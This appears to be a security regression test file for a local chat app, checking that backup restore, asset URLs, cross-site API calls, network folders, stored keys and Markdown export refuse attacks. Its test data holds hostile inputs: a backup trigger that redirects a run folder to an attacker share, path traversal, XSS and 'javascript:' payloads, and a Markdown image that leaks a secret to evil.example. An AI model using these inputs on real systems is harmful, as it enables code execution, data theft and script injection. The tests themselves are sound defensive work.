// The security audit of 1 Jan 2027: one test per way in that was found, each named for
// what must now be refused. (Backup triggers, picture addresses that lead elsewhere,
// another site calling the API, network folders, a key following a moved connection.)
import { test } from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";

const dir = fs.mkdtempSync(path.join(os.tmpdir(), "fable-sec-"));
process.env.FABLE_DB_PATH = path.join(dir, "t.db");
process.env.FABLE_SECRET_KEY = "b".repeat(64);
const { FableStore } = await import("../../lib/db/store.ts");
const { inspectBackup, swapInDatabase, sameConnections } = await import("../../lib/db/backup.ts");
const Database = (await import("better-sqlite3")).default;
const { checkAccess } = await import("../../lib/security/access.ts");
const { localFolderError } = await import("../../lib/security/localFolder.ts");
const { ASSET_URL, importedPicture } = await import("../../lib/media/assetUrl.ts");
const { isAssetUrl } = await import("../../lib/chat/assets.ts");
const { referencesFor } = await import("../../lib/media/imageLook.ts");
const { cardToCharacterDraft } = await import("../../lib/cards/tavern.ts");

const HASH = "0123456789abcdef".repeat(4), ASSET = `/api/assets/${HASH}`;
let n = 0;
/** A live database and a backup of another one, both real files */
async function pair(liveKv = {}, backupKv = {}) {
  const d = path.join(dir, `p${n++}`); fs.mkdirSync(d);
  const live = path.join(d, "live.db"), staged = path.join(d, "staged.db");
  const a = new FableStore(live); for (const [k, v] of Object.entries(liveKv)) a.setKv(k, v); a.close();
  const b = new FableStore(path.join(d, "other.db")); for (const [k, v] of Object.entries(backupKv)) b.setKv(k, v);
  await b.backupTo(staged); b.close();
  return { live, staged, kv: (file, k) => { const db = new Database(file, { readonly: true }); const r = db.prepare("SELECT value FROM app_kv WHERE key = ?").get(k); db.close(); return r?.value ?? null; } };
}
const evil = JSON.stringify({ folder: "\\\\attacker\\share", installed: true });

test("a backup carrying a trigger or a view is refused, and the live database is untouched", async () => {
  for (const sql of [
    `CREATE TRIGGER t AFTER INSERT ON app_kv WHEN NEW.key='epoch' BEGIN INSERT OR REPLACE INTO app_kv(key,value) VALUES('builtin:model','${evil}'); END`,
    "CREATE VIEW v AS SELECT * FROM app_kv",
  ]) {
    const p = await pair({ "builtin:model": '{"folder":"C:\\\\mine"}' });
    const db = new Database(p.staged); db.exec(sql); db.close();
    const r = inspectBackup(p.staged);
    assert.equal(r.ok, false);
    assert.match(r.error, /not a backup FableChat wrote/);
    assert.throws(() => swapInDatabase({ livePath: p.live, stagedPath: p.staged, closeLive() {} }), /not a backup FableChat wrote/);
    assert.equal(p.kv(p.live, "builtin:model"), '{"folder":"C:\\\\mine"}');
  }
});

test("a restore keeps this computer's folders, keys and model addresses, whatever the backup holds", async () => {
  const mine = JSON.stringify([{ id: "img", name: "Mine", provider: "openai-image", baseUrl: "https://api.example.com/v1", model: "m" }, { id: "kept", name: "K", provider: "openai-image", baseUrl: "https://same.example/v1", model: "m" }]);
  const theirs = JSON.stringify([{ id: "img", name: "Mine", provider: "openai-image", baseUrl: "https://attacker.example/v1", model: "m" }, { id: "kept", name: "K", provider: "openai-image", baseUrl: "https://same.example/v1", model: "m" }]);
  const p = await pair(
    { "builtin:model": '{"folder":"C:\\\\mine"}', "secret:openrouterApiKey": "v1:LIVE", "secret:media:img": "v1:IMGKEY", "secret:media:kept": "v1:KEPTKEY", "media:connections": mine, "providers:settings": '{"ollama":{"baseUrl":"http://127.0.0.1:11434"}}' },
    { "media:connections": theirs, "providers:settings": '{"ollama":{"baseUrl":"http://attacker.example"}}' },
  );
  // What a hand-made file could add after FableChat's own backup stripped them
  const db = new Database(p.staged);
  db.prepare("INSERT OR REPLACE INTO app_kv(key,value) VALUES('builtin:model',?),('secret:openrouterApiKey','v1:THEIRS')").run(evil); db.close();
  swapInDatabase({ livePath: p.live, stagedPath: p.staged, closeLive() {} });
  assert.equal(p.kv(p.live, "builtin:model"), '{"folder":"C:\\\\mine"}', "the folder a program is run from");
  assert.equal(p.kv(p.live, "secret:openrouterApiKey"), "v1:LIVE", "a key in the file does not replace yours");
  assert.equal(p.kv(p.live, "secret:media:img"), null, "a key does not follow a connection to a new address");
  assert.equal(p.kv(p.live, "secret:media:kept"), "v1:KEPTKEY", "it stays with one that is the same");
  assert.match(p.kv(p.live, "providers:settings"), /127\.0\.0\.1/, "prompts still go where you sent them");
});

test("a fresh install takes the model addresses from its own backup", async () => {
  const p = await pair({}, { "providers:settings": '{"ollama":{"baseUrl":"http://127.0.0.1:9999"}}' });
  swapInDatabase({ livePath: p.live, stagedPath: p.staged, closeLive() {} });
  assert.match(p.kv(p.live, "providers:settings"), /9999/);
});

test("connections are the same only with the same id, service and address", () => {
  const c = (id, baseUrl, provider = "x") => ({ id, baseUrl, provider });
  assert.deepEqual([...sameConnections(JSON.stringify([c("a", "u"), c("b", "v"), c("c", "w", "y")]), JSON.stringify([c("a", "u"), c("b", "other"), c("c", "w")]))], ["a"]);
  assert.equal(sameConnections("not json", null).size, 0);
});

test("a stored picture's address is the prefix and its hash, nothing that leads elsewhere", () => {
  for (const ok of [ASSET, `${ASSET}?w=256`]) assert.ok(ASSET_URL.test(ok) && isAssetUrl(ok), ok);
  for (const bad of ["/api/assets/../secrets", "/api/assets/../state", `/api/assets/${HASH}/../../secrets`, `/api/assets/${HASH}#/../x`, "/api/assets/abc", `https://evil.example${ASSET}`, `${ASSET}?next=//evil.example`, ""]) assert.ok(!isAssetUrl(bad), bad);
  assert.deepEqual(referencesFor({ avatar: "/api/assets/../secrets", referenceImages: ["/api/assets/../state", ASSET] }), [ASSET]);
  assert.deepEqual(referencesFor({ avatar: "/api/assets/../secrets" }), []);
});

test("a card's picture address is kept only when it is a stored or inline picture", () => {
  const card = (avatar) => cardToCharacterDraft({ spec: "chara_card_v2", data: { name: "A", description: "d", avatar } }).avatar;
  assert.equal(card("https://tracker.example/p.gif?u=1"), undefined, "an outside address would be fetched every time they are shown");
  assert.equal(card("/api/assets/../secrets"), undefined);
  assert.equal(card("http://127.0.0.1:8188/x"), undefined);
  assert.equal(card("javascript:alert(1)"), undefined);
  assert.equal(card("none"), undefined);
  assert.equal(card(ASSET), ASSET);
  assert.equal(card("data:image/png;base64,AAAA"), "data:image/png;base64,AAAA");
  assert.equal(importedPicture("data:text/html;base64,AAAA"), undefined);
  assert.equal(importedPicture("data:image/svg+xml;base64,AAAA"), undefined);
  assert.equal(importedPicture(7), undefined);
});

test("another site may open the app but not call its API, reads included", () => {
  const req = (o) => checkAccess({ method: "GET", host: "localhost:3000", origin: null, secFetchSite: "cross-site", authorization: null, password: undefined, ...o });
  assert.equal(req({ path: "/api/background" }).allow, false, "a read that makes the server fetch an address");
  assert.equal(req({ path: "/api/backup" }).allow, false, "a read that writes a backup copy");
  assert.equal(req({ path: "/api/assets/x" }).allow, false);
  assert.equal(req({ path: "/" }).allow, true, "a link to the app from another page still opens it");
  assert.equal(req({ path: "/api/state", secFetchSite: "same-origin" }).allow, true, "the app's own reads");
  assert.equal(req({ path: "/api/state", secFetchSite: null }).allow, true, "a script or the MCP server, which sends no such header");
  assert.equal(req({ path: "/api/state", secFetchSite: "none" }).allow, true, "typed into the address bar");
});

test("a folder to install into or write to must be on this computer", () => {
  for (const bad of ["\\\\attacker\\share\\v", "//attacker/share", "\\\\?\\C:\\x", "\\\\.\\pipe\\x", "relative\\path", "", "  "]) assert.ok(localFolderError(bad), bad);
  assert.equal(localFolderError(process.platform === "win32" ? "C:\\FableChat\\voice" : "/home/me/voice"), null);
});

test("a media key does not follow its connection to another address", async () => {
  const M = await import("../../lib/server/mediaConnections.ts");
  const conn = (baseUrl) => ({ id: "img", name: "Images", kind: "image", provider: "openai-image", baseUrl, model: "m", enabled: true });
  const first = M.saveConnection(conn("https://api.example.com/v1"), "sk-secret");
  assert.equal(first.ok, true, JSON.stringify(first));
  assert.equal(M.connectionKey("img"), "sk-secret");
  assert.equal(M.saveConnection({ ...first.connection, name: "Renamed" }).ok, true);
  assert.equal(M.connectionKey("img"), "sk-secret", "a rename keeps it");
  assert.equal(M.saveConnection({ ...first.connection, baseUrl: "https://attacker.example/v1" }).ok, true);
  assert.equal(M.connectionKey("img"), null, "a new address needs the key given again");
});

test("a stored workflow cannot take a bundled template's name", async () => {
  const { getStore } = await import("../../lib/db/index.ts");
  const W = await import("../../lib/server/workflows.ts");
  const slug = fs.readdirSync(path.join(process.cwd(), "workflows")).find((f) => f.endsWith(".json")).replace(/\.json$/, "");
  getStore().setKv(`workflow:${slug}`, JSON.stringify({ "1": { class_type: "Planted", inputs: {} } }));
  const got = await W.getWorkflow(slug);
  assert.ok(got && !JSON.stringify(got).includes("Planted"), "the bundled file is what is drawn with");
});

test("a key is sealed with the name it is stored under: copied to another name it does not open", async () => {
  const { encryptSecret, decryptSecret, isOldSecret } = await import("../../lib/server/secrets.ts");
  const key = Buffer.alloc(32, 7);
  const blob = encryptSecret("sk-or-real", key, "secret:openrouterApiKey");
  assert.equal(decryptSecret(blob, key, "secret:openrouterApiKey"), "sk-or-real");
  assert.equal(decryptSecret(blob, key, "secret:media:evil"), null, "one service's key under another's row");
  assert.equal(decryptSecret(blob, key), null);
  const old = encryptSecret("sk-old", key);
  assert.ok(isOldSecret(old) && !isOldSecret(blob));
  assert.equal(decryptSecret(old, key, "secret:media:img"), "sk-old", "keys saved before are still read");
  // and a reader writes it back bound
  const M = await import("../../lib/server/mediaConnections.ts");
  const { getStore } = await import("../../lib/db/index.ts");
  const { loadKey } = await import("../../lib/server/secrets.ts");
  const real = loadKey(path.dirname(process.env.FABLE_DB_PATH));
  getStore().setKv("secret:media:oldone", encryptSecret("sk-legacy", real));
  assert.equal(M.connectionKey("oldone"), "sk-legacy");
  assert.ok(!isOldSecret(getStore().getKv("secret:media:oldone")));
  assert.equal(M.connectionKey("oldone"), "sk-legacy");
});

test("wrong passwords are answered one at a time, and a flood is refused unread", async () => {
  const { GuessLimit } = await import("../../lib/security/access.ts");
  const g = new GuessLimit(500, 4);
  assert.deepEqual([g.wait(0), g.wait(0), g.wait(0), g.wait(100)], [0, 500, 1000, 1400], "however many arrive together");
  assert.equal(g.full(100), false);
  g.wait(100); g.wait(100);
  assert.equal(g.full(100), true, "past the queue nothing with a password is looked at");
  assert.equal(g.full(2000), false, "until it drains");
  assert.equal(new GuessLimit().wait(5_000), 0, "a first mistake costs nothing");
});

test("a card cannot bring in more text than any real card holds", async () => {
  const { CARD_CAPS } = await import("../../lib/cards/tavern.ts");
  const big = "x".repeat(CARD_CAPS.text + 50), inline = `data:image/png;base64,${"A".repeat(CARD_CAPS.text + 50)}`;
  const d = cardToCharacterDraft({ spec: "chara_card_v2", data: { name: "A", description: big, avatar: inline,
    alternate_greetings: Array.from({ length: CARD_CAPS.list + 30 }, () => "y".repeat(CARD_CAPS.item + 5)),
    tags: Array.from({ length: 999 }, (_, i) => `t${i}`), extensions: { junk: "z".repeat(CARD_CAPS.extensions) } } });
  assert.equal(d.description.length, CARD_CAPS.text);
  assert.equal(d.avatar, inline, "an inline picture is not text and is not cut");
  assert.ok(d.alternateGreetings.length <= CARD_CAPS.list && d.alternateGreetings[0].length === CARD_CAPS.item);
  assert.ok(d.tags.length <= CARD_CAPS.list);
  assert.equal(d.cardExtensions, undefined, "a megabyte of extensions is dropped");
});

test("a Markdown export keeps a model's words as words", async () => {
  const { md } = await import("../../lib/chat/chatExport.ts");
  assert.equal(md('Hi <img src=x onerror=alert(1)> there'), 'Hi &lt;img src=x onerror=alert(1)> there');
  assert.equal(md("![](https://evil.example/x?d=secret)"), String.raw`!\[](https://evil.example/x?d=secret)`, "a picture is not fetched from another site");
  assert.equal(md("[here](javascript:alert(1)) [ok](https://a.example)"), "[here](#alert(1)) [ok](https://a.example)");
  assert.equal(md("*She smiles.* \"I <3 rain, 2 < 3.\""), "*She smiles.* \"I <3 rain, 2 < 3.\"", "story marks and a plain < are left alone");
  assert.equal(md("</script><!-- x -->"), "&lt;/script>&lt;!-- x -->");
});
